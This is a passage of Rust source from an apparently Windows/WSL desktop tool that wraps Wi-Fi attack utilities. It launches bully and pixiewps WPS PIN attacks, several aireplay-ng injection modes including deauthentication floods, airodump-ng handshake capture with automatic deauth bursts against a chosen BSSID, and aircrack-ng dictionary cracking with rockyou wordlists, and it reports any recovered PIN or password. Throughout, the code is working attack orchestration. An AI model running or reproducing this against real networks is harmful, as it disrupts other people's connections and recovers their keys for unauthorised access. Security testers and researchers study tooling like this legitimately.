        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxBullyResult {
                    message: sin_antena_message(&out),
                    output: out.clone(),
                    ..Default::default()
                };
            }
            let cancelled = out.contains("BULLY_CANCELADO");
            let (pin, psk) = parse_bully_output(&out);
            let success = pin.is_some() || psk.is_some();
            if out.contains("pcap_activate status -5") || out.contains("No such device exists") {
                let iface = out
                    .lines()
                    .find(|l| l.contains("LINUX_IFACE="))
                    .unwrap_or("(sin LINUX_IFACE)");
                return LinuxBullyResult {
                    message: format!(
                        "❌ La antena no expone interfaz para pcap (pcap_activate -5). {iface} \
                         Revisa «Estado motor Linux» y vuelve a adjuntar; si persiste, el driver/firmware \
                         no creó la interfaz en modo monitor."
                    ),
                    ..Default::default()
                };
            }
            let mut message = if let Some(k) = &psk {
                format!("✅ Clave recuperada: {k}{}", pin.as_ref().map(|p| format!(" (PIN {p})")).unwrap_or_default())
            } else if let Some(p) = &pin {
                format!("🔑 PIN recuperado: {p} (sin clave de red en la salida)")
            } else if cancelled {
                "⏹ bully cancelado por el usuario (Detener).".into()
            } else {
                format!("⚠️ bully sin PIN/clave en {secs}s (ver salida)")
            };
            if !success && channel > 14 {
                message.push_str(" Nota: 5 GHz con AIC no asocia en este build (TX de assoc). Para bully 2,4 usa RT73.");
            }
            LinuxBullyResult { success, pin, psk, message, output: out }
        }
        Err(e) => LinuxBullyResult { message: e, ..Default::default() },
    }
}

/// 1.0.154: ejecuta bully con una antena concreta sin cambiar el selector global.
pub async fn linux_bully_antenna(
    bssid: String,
    channel: u8,
    antenna_id: String,
    pin: Option<String>,
    pixie: bool,
    seconds: u64,
) -> LinuxBullyResult {
    linux_bully(bssid, channel, pin, Some(pixie), Some(seconds), Some(antenna_id)).await
}

/// 1.0.154: 2,4 GHz usa RT73; 5 GHz usa AIC.
fn choose_bully_antenna(channel: u8) -> &'static str {
    if channel <= 14 { "148f:2573" } else { "a69c:8d83" }
}

/// Ataque WPS con bully en Linux (acotado por `seconds`, 20-3600 s desde
/// `config/uifipill.json`).
#[command]
pub async fn linux_bully_auto(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
) -> LinuxBullyResult {
    let antenna = choose_bully_antenna(channel);
    let secs = linux_cfg_seconds("linux.bullySeconds", seconds.unwrap_or(300));
    linux_bully(bssid, channel, pin, Some(pixie.unwrap_or(false)), Some(secs), Some(antenna.to_string())).await
}

/// Ataque WPS con bully en Linux (acotado por `seconds`, 20-3600 s desde
/// `config/uifipill.json`).
#[command]
pub async fn linux_bully(
    bssid: String,
    channel: u8,
    pin: Option<String>,
    pixie: Option<bool>,
    seconds: Option<u64>,
    antenna: Option<String>,
) -> LinuxBullyResult {
    let pixie = pixie.unwrap_or(false);
    let secs = linux_cfg_seconds("linux.bullySeconds", seconds.unwrap_or(300));
    let antenna_id = antenna.unwrap_or_else(active_antenna_id);
    tauri::async_runtime::spawn_blocking(move || bully_blocking(bssid, channel, pin, pixie, secs, &antenna_id))
        .await
        .unwrap_or_else(|_| LinuxBullyResult { message: "join error".into(), ..Default::default() })
}



#[derive(Serialize, Default)]
pub struct LinuxPixieResult {
    pub success: bool,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub message: String,
    pub output: String,
}

/// Extrae el PIN de la salida de pixiewps (líneas `[+] PIN found: 12345670` / `WPS PIN: 12345670`).
fn parse_pixiewps_output(text: &str) -> Option<String> {
    for line in text.lines() {
        let t = line.trim();
        for token in ["PIN found", "WPS PIN:"] {
            if let Some(rest) = t.split(token).nth(1) {
                let v = rest
                    .split_whitespace()
                    .next()
                    .unwrap_or("")
                    .trim_matches(':')
                    .trim_matches('\'')
                    .trim();
                if v.len() >= 7 && v.chars().all(|c| c.is_ascii_digit()) {
                    return Some(v.to_string());
                }
            }
        }
    }
    None
}

/// Ataque WPS Pixie offline con pixiewps en Linux.
///
/// pixiewps es puramente offline: no necesita interfaz WiFi ni canal, solo los
/// valores capturados de un intercambio WPS (PKE, PKR, E-Hash1, E-Hash2,
/// AuthKey y opcionalmente E-Nonce). Los campos `bssid`/`channel` se aceptan
/// por consistencia con el resto de herramientas WPS y se informan en el
/// mensaje, pero no se pasan al binario.
#[allow(clippy::too_many_arguments)]
/// Justificación: mapea 1:1 a los parámetros de pixiewps (PKE/PKR/E-Hash1/2/AuthKey/E-Nonce)
/// más objetivo y timeout; un struct no aportaría claridad y complicaría la firma desde Tauri.
fn pixiewps_blocking(
    bssid: Option<String>,
    channel: Option<u8>,
    pke: Option<String>,
    pkr: Option<String>,
    ehash1: Option<String>,
    ehash2: Option<String>,
    authkey: Option<String>,
    e_nonce: Option<String>,
    seconds: u64,
) -> LinuxPixieResult {
    let _guard = rf_guard();
    if !which_tool("pixiewps") {
        return LinuxPixieResult {
            message: "❌ pixiewps no está instalado en WSL (uifipill-wps). Instálalo o se saltará automáticamente.".into(),
            ..Default::default()
        };
    }
    let secs = seconds.clamp(20, 3600);
    let target = bssid.as_deref().unwrap_or("(sin objetivo)");
    let ch = channel.map(|c| c.to_string()).unwrap_or_else(|| "auto".to_string());

    // Parámetros obligatorios de pixiewps.
    let missing: Vec<&str> = [
        ("PKE", pke.as_deref()),
        ("PKR", pkr.as_deref()),
        ("E-Hash1", ehash1.as_deref()),
        ("E-Hash2", ehash2.as_deref()),
        ("AuthKey", authkey.as_deref()),
    ]
    .into_iter()
    .filter_map(|(name, v)| v.is_none().then_some(name))
    .collect();
    if !missing.is_empty() {
        return LinuxPixieResult {
            success: false,
            message: format!(
                "❌ pixiewps necesita los valores capturados del intercambio WPS (faltan: {}) \
                 Captura primero M2/M4 con reaver/bully o con captura pasiva, luego pasa pke/pkr/ehash1/ehash2/authkey.",
                missing.join(", ")
            ),
            ..Default::default()
        };
    }

    let mut args: Vec<String> = Vec::new();
    args.push(format!("-e {}", pke.as_deref().unwrap()));
    args.push(format!("-r {}", pkr.as_deref().unwrap()));
    args.push(format!("-s {}", ehash1.as_deref().unwrap()));
    args.push(format!("-z {}", ehash2.as_deref().unwrap()));
    args.push(format!("-a {}", authkey.as_deref().unwrap()));
    if let Some(n) = e_nonce.as_deref().filter(|s| !s.is_empty()) {
        args.push(format!("-n {n}"));
    }

    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let args_joined = args.join(" ");
    let script = format!(
        "timeout {secs} pixiewps {args_joined} 2>&1 & ppid=$!; \
         while kill -0 $ppid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $ppid 2>/dev/null; echo PIXIEWPS_CANCELADO; break; fi; \
           sleep 1; \
         done; \
         wait $ppid 2>/dev/null; {}",
        detach_script("")
    );

    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxPixieResult {
                    message: sin_antena_message(&out),
                    output: out.clone(),
                    ..Default::default()
                };
            }
            let cancelled = out.contains("PIXIEWPS_CANCELADO");
            let pin = parse_pixiewps_output(&out);
            let success = pin.is_some();
            if out.contains("not found") || out.contains("PIN not found") {
                return LinuxPixieResult {
                    success: false,
                    message: format!("❌ pixiewps no pudo recuperar el PIN contra {target} CH{ch} (ver salida)"),
                    output: out,
                    ..Default::default()
                };
            }
            let message = if let Some(p) = &pin {
                format!("🔑 PIN recuperado por pixiewps: {p} contra {target} CH{ch}")
            } else if cancelled {
                "⏹ pixiewps cancelado por el usuario (Detener).".into()
            } else {
                format!("⚠️ pixiewps sin PIN en {secs}s contra {target} CH{ch} (ver salida)")
            };
            LinuxPixieResult { success, pin, psk: None, message, output: out }
        }
        Err(e) => LinuxPixieResult { message: e, ..Default::default() },
    }
}

/// 1.0.155: ataque WPS Pixie offline con pixiewps en Linux (acotado por `seconds`, 20-3600 s).
#[allow(clippy::too_many_arguments)]
/// Justificación: idéntica a `pixiewps_blocking`; expone los parámetros de pixiewps 1:1 desde Tauri.
#[command]
pub async fn linux_pixiewps_auto(
    bssid: Option<String>,
    channel: Option<u8>,
    pke: Option<String>,
    pkr: Option<String>,
    ehash1: Option<String>,
    ehash2: Option<String>,
    authkey: Option<String>,
    e_nonce: Option<String>,
    seconds: Option<u64>,
) -> LinuxPixieResult {
    let secs = linux_cfg_seconds("linux.pixiewpsSeconds", seconds.unwrap_or(120));
    tauri::async_runtime::spawn_blocking(move || {
        pixiewps_blocking(bssid, channel, pke, pkr, ehash1, ehash2, authkey, e_nonce, secs)
    })
    .await
    .unwrap_or_else(|_| LinuxPixieResult { message: "join error".into(), ..Default::default() })
}

/// 1.0.155: ataque WPS Pixie offline con pixiewps en Linux (acotado por `seconds`, 20-3600 s).
#[allow(clippy::too_many_arguments)]
/// Justificación: idéntica a `pixiewps_blocking`; expone los parámetros de pixiewps 1:1 desde Tauri.
#[command]
pub async fn linux_pixiewps(
    bssid: Option<String>,
    channel: Option<u8>,
    pke: Option<String>,
    pkr: Option<String>,
    ehash1: Option<String>,
    ehash2: Option<String>,
    authkey: Option<String>,
    e_nonce: Option<String>,
    seconds: Option<u64>,
) -> LinuxPixieResult {
    let secs = linux_cfg_seconds("linux.pixiewpsSeconds", seconds.unwrap_or(120));
    tauri::async_runtime::spawn_blocking(move || {
        pixiewps_blocking(bssid, channel, pke, pkr, ehash1, ehash2, authkey, e_nonce, secs)
    })
    .await
    .unwrap_or_else(|_| LinuxPixieResult { message: "join error".into(), ..Default::default() })
}



#[derive(Serialize, Default)]
pub struct LinuxCaptureResult {
    pub success: bool,
    pub message: String,
    pub pcap_path: String,
    pub output: String,
}

fn valid_channel(ch: u8) -> bool {
    (1..=14).contains(&ch) || (32..=177).contains(&ch)
}

fn linux_rf_status_blocking() -> LinuxResult {
    let _guard = rf_guard();
    let rf_id = active_antenna_id();
    let busid = match antenna_busid_for(&rf_id) {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let script = format!(
        "{}iw dev \"$iface\" info 2>&1; echo '---'; iwconfig \"$iface\" 2>/dev/null | head -5; {}",
        attach_and_iface(&rf_id, &busid),
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            LinuxResult { success: true, message: "Estado RF Linux leído.".into(), output: out, ..Default::default() }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_rf_status() -> LinuxResult {
    tauri::async_runtime::spawn_blocking(linux_rf_status_blocking)
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn linux_set_channel_blocking(channel: u8) -> LinuxResult {
    let _guard = rf_guard();
    if !valid_channel(channel) {
        return LinuxResult::fail(format!("❌ Canal inválido: {channel}"));
    }
    let rf_id = active_antenna_id();
    let busid = match antenna_busid_for(&rf_id) {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let script = format!(
        "{}{}iw dev \"$iface\" set channel {channel} 2>&1; echo CHAN=$?; iw dev \"$iface\" info 2>&1 | grep channel; {}",
        attach_and_iface(&rf_id, &busid),
        SET_MONITOR,
        detach_script(&busid)
    );
    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            let ok = out.contains("CHAN=0");
            LinuxResult {
                success: ok,
                message: if ok { format!("Canal {channel} fijado (Linux).") } else { format!("No se pudo fijar canal {channel}.") },
                output: out,
                ..Default::default()
            }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_set_channel(channel: u8) -> LinuxResult {
    tauri::async_runtime::spawn_blocking(move || linux_set_channel_blocking(channel))
        .await
        .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn airplay_blocking(
    mode: String,
    bssid: Option<String>,
    client: Option<String>,
    count: Option<u16>,
    source_mac: Option<String>,
    channel: Option<u8>,
) -> LinuxResult {
    let _guard = rf_guard();
    let mode = mode.trim().to_lowercase();
    let bssid = bssid.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
    let client = client.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
    let source_mac = source_mac.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
    let channel = channel.filter(|c| valid_channel(*c));

    macro_rules! req {
      ($opt:expr, $msg:literal) => {
        match $opt {
          Some(v) => v,
          None => return LinuxResult::fail($msg.into()),
        }
      };
    }

    let (aireplay_mode, bssid_arg, client_arg, source_arg, count) = match mode.as_str() {
        "deauth" => {
            let b = req!(bssid.as_deref(), "❌ deauth: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let c = client.as_deref();
            if let Some(x) = c { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC cliente inválida: {x}")); } }
            ( "--deauth".to_string(), format!("-a {b} "), c.map(|x| format!("-c {x} ")).unwrap_or_default(),
              String::new(), count.unwrap_or(10).clamp(1, 200).to_string() )
        }
        "disassoc" => {
            let b = req!(bssid.as_deref(), "❌ disassoc: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let c = client.as_deref();
            if let Some(x) = c { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC cliente inválida: {x}")); } }
            ( "--disassoc".to_string(), format!("-a {b} "), c.map(|x| format!("-c {x} ")).unwrap_or_default(),
              String::new(), count.unwrap_or(5).clamp(1, 200).to_string() )
        }
        "fakeauth" => {
            let b = req!(bssid.as_deref(), "❌ fakeauth: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = req!(source_mac.as_deref(), "❌ fakeauth: falta MAC origen");
            if !valid_mac(s) { return LinuxResult::fail(format!("❌ MAC origen inválida: {s}")); }
            ( "--fakeauth".to_string(), format!("-a {b} "), String::new(), format!("-h {s} "), count.unwrap_or(1).clamp(1, 200).to_string() )
        }
        "arp_replay" | "arpreplay" => {
            let b = req!(bssid.as_deref(), "❌ arp_replay: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = source_mac.as_deref();
            if let Some(x) = s { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC origen inválida: {x}")); } }
            ( "--arpreplay".to_string(), format!("-a {b} "), String::new(), s.map(|x| format!("-h {x} ")).unwrap_or_default(), String::new() )
        }
        "chopchop" => {
            let b = req!(bssid.as_deref(), "❌ chopchop: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = req!(source_mac.as_deref(), "❌ chopchop: falta MAC origen");
            if !valid_mac(s) { return LinuxResult::fail(format!("❌ MAC origen inválida: {s}")); }
            ( "--chopchop".to_string(), format!("-a {b} "), String::new(), format!("-h {s} "), String::new() )
        }
        "fragment" => {
            let b = req!(bssid.as_deref(), "❌ fragment: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let s = source_mac.as_deref();
            if let Some(x) = s { if !valid_mac(x) { return LinuxResult::fail(format!("❌ MAC origen inválida: {x}")); } }
            ( "--fragment".to_string(), format!("-a {b} "), String::new(), s.map(|x| format!("-h {x} ")).unwrap_or_default(), String::new() )
        }
        "cafe-latte" | "cafe_latte" => {
            let b = req!(bssid.as_deref(), "❌ cafe-latte: falta BSSID");
            if !valid_mac(b) { return LinuxResult::fail(format!("❌ BSSID inválido: {b}")); }
            let c = req!(client.as_deref(), "❌ cafe-latte: falta MAC cliente");
            if !valid_mac(c) { return LinuxResult::fail(format!("❌ MAC cliente inválida: {c}")); }
            ( "--cafe-latte".to_string(), format!("-a {b} "), String::new(), format!("-h {c} "), String::new() )
        }
        "injection_test" => ( "--test".to_string(), String::new(), String::new(), String::new(), String::new() ),
        "interactive" => return LinuxResult::fail("❌ Inyección interactiva no está soportada por el motor Linux (requiere consola/TTY).".into()),
        other => return LinuxResult::fail(format!("❌ Modo de aireplay no reconocido: {other}")),
    };

    let rf_id = active_antenna_id();
    let busid = match antenna_busid_for(&rf_id) {
        Ok(b) => b,
        Err(e) => return LinuxResult::fail(format!("❌ {e}")),
    };
    let channel_cmd = match channel {
        Some(ch) => format!("iw dev \"$iface\" set channel {ch} 2>/dev/null; "),
        None => String::new(),
    };
    // Detener (fichero de cancelación compartido) y tope de 120 s: algunos
    // modos de aireplay-ng (--arpreplay, --test, ...) no terminan solos.
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}{}aireplay-ng {aireplay_mode} {count} {bssid_arg}{client_arg}{source_arg}\"$iface\" 2>&1 & apid=$!; \
         n=0; \
         while kill -0 $apid 2>/dev/null; do \
           if [ -f '{cancel_wsl}' ]; then kill $apid 2>/dev/null; echo AIRPLAY_CANCELADO; break; fi; \
           if [ $n -ge 120 ]; then kill $apid 2>/dev/null; echo AIRPLAY_TIMEOUT; break; fi; \
           sleep 1; n=$((n+1)); \
         done; \
         wait $apid 2>/dev/null; echo EXIT=$?; {}",
        attach_and_iface(&rf_id, &busid),
        SET_MONITOR,
        channel_cmd,
        detach_script(&busid),
        aireplay_mode = aireplay_mode,
        bssid_arg = bssid_arg,
        client_arg = client_arg,
        source_arg = source_arg,
    );

    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxResult::fail(sin_antena_message(&out));
            }
            let cancelled = out.contains("AIRPLAY_CANCELADO");
            let timedout = out.contains("AIRPLAY_TIMEOUT");
            let bad = ["Invalid", "usage:", "not found", "No such device", "pcap_activate status"];
            let ok = !cancelled
                && !bad.iter().any(|b| out.to_lowercase().contains(&b.to_lowercase()))
                && (out.contains("EXIT=0") || out.contains("Injection is working")
                    || out.contains("Association successful") || out.contains("Sent "));
            let message = if ok {
                format!("aireplay-ng {mode} OK contra {}{}", bssid.as_deref().unwrap_or("(sin objetivo)"),
                    if channel.is_some() { format!(" CH{channel:?}") } else { String::new() })
            } else if cancelled {
                format!("aireplay-ng {mode} cancelado por el usuario (Detener).")
            } else if timedout {
                format!("aireplay-ng {mode} cortado a los 120 s sin confirmación clara.")
            } else {
                format!("aireplay-ng {mode} sin confirmación clara.")
            };
            LinuxResult { success: ok, message, output: out, ..Default::default() }
        }
        Err(e) => LinuxResult::fail(e),
    }
}

#[command]
pub async fn linux_airplay(
    mode: String,
    bssid: Option<String>,
    client: Option<String>,
    count: Option<u16>,
    source_mac: Option<String>,
    channel: Option<u8>,
) -> LinuxResult {
    tauri::async_runtime::spawn_blocking(move || {
        airplay_blocking(mode, bssid, client, count, source_mac, channel)
    })
    .await
    .unwrap_or_else(|_| LinuxResult::fail("join error".into()))
}

fn capture_pcap_blocking(
    bssid: String,
    channel: u8,
    seconds: u64,
    deauth_count: u16,
    client: Option<String>,
) -> LinuxCaptureResult {
    let _guard = rf_guard();
    let bssid = bssid.trim().to_lowercase();
    if !valid_mac(&bssid) {
        return LinuxCaptureResult { message: "❌ BSSID inválido".into(), ..Default::default() };
    }
    if !valid_channel(channel) {
        return LinuxCaptureResult { message: format!("❌ Canal inválido: {channel}"), ..Default::default() };
    }
    let secs = seconds.clamp(10, 300);
    let deauth_count = deauth_count.min(200);
    let client_arg = match client.as_deref().map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty()) {
        Some(c) if valid_mac(&c) => format!("-c {c} "),
        Some(c) => return LinuxCaptureResult { message: format!("❌ MAC cliente inválida: {c}"), ..Default::default() },
        None => String::new(),
    };
    let rf_id = active_antenna_id();
    let busid = match antenna_busid_for(&rf_id) {
        Ok(b) => b,
        Err(e) => return LinuxCaptureResult { message: format!("❌ {e}"), ..Default::default() },
    };

    let win_out = std::env::temp_dir().join(format!("uifipill_linux_cap_{}.pcap", std::process::id()));
    let wsl_out = win_path_to_wsl(&win_out.to_string_lossy());
    let deauth_cmd = if deauth_count > 0 {
        format!(
            "(sleep 4; for n in 1 2 3; do aireplay-ng --deauth {deauth_count} -a {bssid} {client_arg}\"$iface\" 2>&1 || true; sleep 3; done) & deauth_pid=$!;"
        )
    } else {
        "deauth_pid=;".to_string()
    };

    // Detener (mismo fichero de cancelación que reaver/airplay): el bucle
    // sondea la bandera y mata airodump-ng sin esperar a los `seconds`.
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "{}{}iw dev \"$iface\" set channel {channel} 2>/dev/null; \
         rm -f /tmp/uifipill_cap* /tmp/uifipill_deauth.log; \
         {deauth_cmd} \
         timeout {secs} airodump-ng -c {channel} --bssid {bssid} -w /tmp/uifipill_cap --output-format pcap \"$iface\" 2>&1 & cap_pid=$!; \
         ( while kill -0 $cap_pid 2>/dev/null; do \
             if [ -f '{cancel_wsl}' ]; then \
               pkill -f 'airodump-ng.*uifipill_cap' 2>/dev/null || true; \
               kill $cap_pid 2>/dev/null || true; \
               echo CAPTURE_CANCELADO; break; \
             fi; \
             sleep 1; \
           done; \
           wait $cap_pid 2>/dev/null || true; \
         ) & watcher_pid=$!; \
         wait $cap_pid 2>/dev/null || true; \
         wait $watcher_pid 2>/dev/null || true; \
         if [ -n \"$deauth_pid\" ]; then kill $deauth_pid 2>/dev/null || true; wait $deauth_pid 2>/dev/null || true; fi; \
         CAP=$(ls -t /tmp/uifipill_cap*.cap /tmp/uifipill_cap*.pcap /tmp/uifipill_cap*.pcapng 2>/dev/null | head -1); \
         echo CAP_FILE=$CAP; \
         if [ -n \"$CAP\" ] && [ -f \"$CAP\" ]; then cp \"$CAP\" '{wsl_out}' 2>/dev/null && echo COPIED=1 || echo COPIED=0; else echo COPIED=0; fi; {}",
        attach_and_iface(&rf_id, &busid),
        SET_MONITOR,
        detach_script(&busid)
    );

    match run_script(&script) {
        Ok(out) => {
            if out.contains("SIN_ANTENA") {
                return LinuxCaptureResult { message: sin_antena_message(&out), output: out, ..Default::default() };
            }
            let cancelled = out.contains("CAPTURE_CANCELADO");
            let copied = out.contains("COPIED=1");
            let cap_name = out.lines()
                .find(|l| l.starts_with("CAP_FILE="))
                .map(|l| l.trim_start_matches("CAP_FILE=").trim().to_string())
                .unwrap_or_default();
            let win_path = win_out.to_string_lossy().to_string();
            let exists = win_out.exists() && std::fs::metadata(&win_out).map(|m| m.len() > 24).unwrap_or(false);
            let success = copied && exists && !cancelled;
            let message = if success {
                format!("Captura Linux guardada: {win_path} (origen {cap_name})")
            } else if cancelled {
                format!("Captura Linux cancelada por el usuario (Detener).{}",
                    if exists { format!(" Pcap parcial conservado: {win_path}") } else { String::new() })
            } else if cap_name.is_empty() {
                "airodump-ng no generó archivo de captura".to_string()
            } else {
                format!("Captura generada en Linux ({cap_name}) pero no se copió a Windows")
            };
            LinuxCaptureResult {
                success,
                pcap_path: if success { win_path } else { String::new() },
                message,
                output: out,
            }
        }
        Err(e) => LinuxCaptureResult { message: e, ..Default::default() },
    }
}

#[command]
pub async fn linux_capture_pcap(
    bssid: String,
    channel: u8,
    seconds: Option<u64>,
    deauth_count: Option<u16>,
    client: Option<String>,
) -> LinuxCaptureResult {
    let secs = seconds.unwrap_or(60);
    let deauth = deauth_count.unwrap_or(5);
    tauri::async_runtime::spawn_blocking(move || capture_pcap_blocking(bssid, channel, secs, deauth, client))
        .await
        .unwrap_or_else(|_| LinuxCaptureResult { message: "join error".into(), ..Default::default() })
}
#[derive(Serialize, Default)]
pub struct LinuxCrackResult {
    pub success: bool,
    pub found: bool,
    pub password: Option<String>,
    pub key_found_line: Option<String>,
    pub message: String,
    pub output: String,
    pub engine: String,
    pub wordlist: Option<String>,
}

fn shq(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\"'\"'"))
}

/// Quita secuencias ANSI CSI (p. ej. `\x1b[8;28H\x1b[2K`): aircrack-ng las
/// emite aunque se redirija a fichero (medido en WSL) y romp�an el parseo de
/// `KEY FOUND! [ clave ]` al encontrar el `[` del propio escape.
fn strip_ansi(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\x1b' && chars.peek() == Some(&'[') {
            chars.next();
            while let Some(n) = chars.next() {
                if ('@'..='~').contains(&n) {
                    break;
                }
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn parse_aircrack_key(output: &str) -> Option<String> {
    let clean = strip_ansi(output);
    for line in clean.lines() {
        if let Some(pos) = line.to_uppercase().find("KEY FOUND!") {
            let tail = &line[pos..];
            if let Some(start) = tail.find('[') {
                if let Some(end) = tail.rfind(']') {
                    if end > start {
                        let key = tail[start + 1..end].trim();
                        if !key.is_empty() {
                            return Some(key.to_string());
                        }
                    }
                }
            }
        }
        let lt = line.trim();
        if let Some(v) = lt.strip_prefix("KEYFILE=") {
            let v = v.trim();
            if !v.is_empty() {
                return Some(v.to_string());
            }
        }
    }
    None
}

fn resolve_wsl_wordlist(wordlist: Option<String>) -> Option<String> {
    let mut candidates: Vec<String> = Vec::new();
    if let Some(w) = wordlist {
        let w = w.trim().to_string();
        if !w.is_empty() {
            candidates.push(win_path_to_wsl(&w));
            candidates.push(w);
        }
    }
    // Rutas comunes (Kali/WSL); sin hardcodear rutas de proyecto.
    for p in [
        "/usr/share/wordlists/rockyou.txt",
        "/usr/share/wordlists/rockyou.txt.gz",
        "/usr/share/wordlists/fasttrack.txt",
        "/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt",
        "/usr/share/dict/words",
    ] { candidates.push(p.to_string()); }
    for cand in candidates {
        let ok = crate::process_util::hidden_command("wsl.exe")
            .args(["-d", &distro(), "--exec", "test", "-f", &cand])
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        if ok {
            return Some(cand);
        }
    }
    None
}

fn crack_aircrack_blocking(
    pcap_path: String,
    bssid: String,
    wordlist: Option<String>,
    seconds: u64,
) -> LinuxCrackResult {
    let pcap_path = pcap_path.trim().to_string();
    let bssid = bssid.trim().to_lowercase();
    if pcap_path.is_empty() {
        return LinuxCrackResult {
            message: "Falta pcap_path".into(),
            engine: "aircrack-ng".into(),
            ..Default::default()
        };
    }
    if !valid_mac(&bssid) {
        return LinuxCrackResult {
            message: "BSSID inválido".into(),
            engine: "aircrack-ng".into(),
            ..Default::default()
        };
    }
    if !which_tool("aircrack-ng") {
        return LinuxCrackResult {
            message: "aircrack-ng no está instalado en uifipill-wps".into(),
            engine: "aircrack-ng".into(),
            ..Default::default()
        };
    }
    let wl = match resolve_wsl_wordlist(wordlist) {
        Some(w) => w,
        None => {
            return LinuxCrackResult {
                message: "No se encontró wordlist en WSL. Pasa una ruta (config linux.wordlist) o coloca rockyou.txt.".into(),
                engine: "aircrack-ng".into(),
                ..Default::default()
            }
        }
    };
    let wsl_pcap = win_path_to_wsl(&pcap_path);
    let pcap_ok = crate::process_util::hidden_command("wsl.exe")
        .args(["-d", &distro(), "--exec", "test", "-f", &wsl_pcap])
        .status()
        .map(|s| s.success())
        .unwrap_or(false);
    if !pcap_ok {
        return LinuxCrackResult {
            message: format!("PCAP no visible en WSL: {wsl_pcap}"),
            engine: "aircrack-ng".into(),
            ..Default::default()
        };
    }
    let secs = seconds.clamp(10, 3600);
    let (cancel_file, cancel_wsl) = linux_cancel_paths();
    let _ = std::fs::remove_file(&cancel_file);
    let script = format!(
        "rm -f /tmp/uifipill_aircrack_$$.out /tmp/uifipill_aircrack_$$.key; \
         timeout {secs} aircrack-ng -a 2 -b {bssid} -w {wl} -l /tmp/uifipill_aircrack_$$.key {pcap} > /tmp/uifipill_aircrack_$$.out 2>&1 & PID=$!; \
         while kill -0 \"$PID\" 2>/dev/null; do if [ -f {cancel} ]; then kill \"$PID\" 2>/dev/null || true; echo CANCELLED=1; break; fi; sleep 1; done; \
         wait \"$PID\" 2>/dev/null || true; \
         cat /tmp/uifipill_aircrack_$$.out 2>/dev/null || true; \
         if [ -f /tmp/uifipill_aircrack_$$.key ]; then echo \"KEYFILE=$(cat /tmp/uifipill_aircrack_$$.key 2>/dev/null || true)\"; rm -f /tmp/uifipill_aircrack_$$.key; fi; \
         rm -f /tmp/uifipill_aircrack_$$.out",
        secs = secs,
        bssid = shq(&bssid),
        wl = shq(&wl),
        pcap = shq(&wsl_pcap),
        cancel = shq(&cancel_wsl),
    );
    let out = crate::process_util::hidden_command("wsl.exe")
        .args(["-d", &distro(), "--exec", "sh", "-lc", &script])
        .output();
    let _ = std::fs::remove_file(&cancel_file);
    match out {
        Ok(o) => {
            let stdout = String::from_utf8_lossy(&o.stdout).to_string();
            let stderr = String::from_utf8_lossy(&o.stderr).to_string();
            let text = format!("{stdout}\n{stderr}");
            let key = parse_aircrack_key(&text);
            let cancelled = text.contains("CANCELLED=1");
            let found = key.is_some();
            let message = if cancelled {
                "Crack cancelado (Detener).".to_string()
            } else if let Some(ref k) = key {
                format!("KEY FOUND: {k}")
            } else if text.to_lowercase().contains("no matching network") {
                "aircrack-ng no encontró handshake del BSSID en el pcap.".to_string()
            } else if text.to_lowercase().contains("passphrase not in dictionary")
                || text.to_lowercase().contains("keys tested")
            {
                "aircrack-ng terminó sin clave (wordlist agotada).".to_string()
            } else {
                "aircrack-ng terminó sin clave (sin handshake en pcap o wordlist agotada).".to_string()
            };
            LinuxCrackResult {
                // Honesto: exito solo con clave real (KEY FOUND / KEYFILE); cancelar o
                // agotar la wordlist no es exito.
                success: found,
                found,
                password: key.clone(),
                key_found_line: key.map(|k| format!("KEY FOUND! [ {k} ]")),
                message,
                output: text.chars().take(12000).collect(),
                engine: "aircrack-ng".into(),
                wordlist: Some(wl),
            }
        }
        Err(e) => LinuxCrackResult {
            message: format!("No se pudo ejecutar aircrack-ng: {e}"),
            engine: "aircrack-ng".into(),
            ..Default::default()
        },
    }
}

